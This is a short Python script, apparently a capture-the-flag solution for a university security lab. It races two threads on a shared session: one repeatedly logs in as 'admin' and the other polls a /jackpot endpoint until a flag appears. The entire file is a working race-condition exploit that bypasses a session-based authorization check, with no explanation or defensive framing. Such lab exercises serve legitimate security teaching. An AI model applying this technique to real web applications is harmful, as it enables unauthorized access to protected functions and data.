import requests
import threading

SERVER = 'http://mustard.stt.rnl.tecnico.ulisboa.pt:25652'

jackpot_url = f"{SERVER}/jackpot"
login_url = f"{SERVER}/login"

session = requests.Session()


def jackpot_loop():
    while True:
        try:
            r = session.get(jackpot_url)
            if "SSof{" in r.text:
                print("[FLAG FOUND]", r.text)
                return
        except Exception as e:
            print("[JACKPOT ERROR]", e)

def login_loop():
    payload = {
        "username": "admin",
        "password": "password"
    }

    while True:
        try:
            r = session.post(login_url, data=payload)
        except Exception as e:
            print("[LOGIN ERROR]", e)


t = threading.Thread(target=jackpot_loop, daemon=True)
t.start()

login_loop()
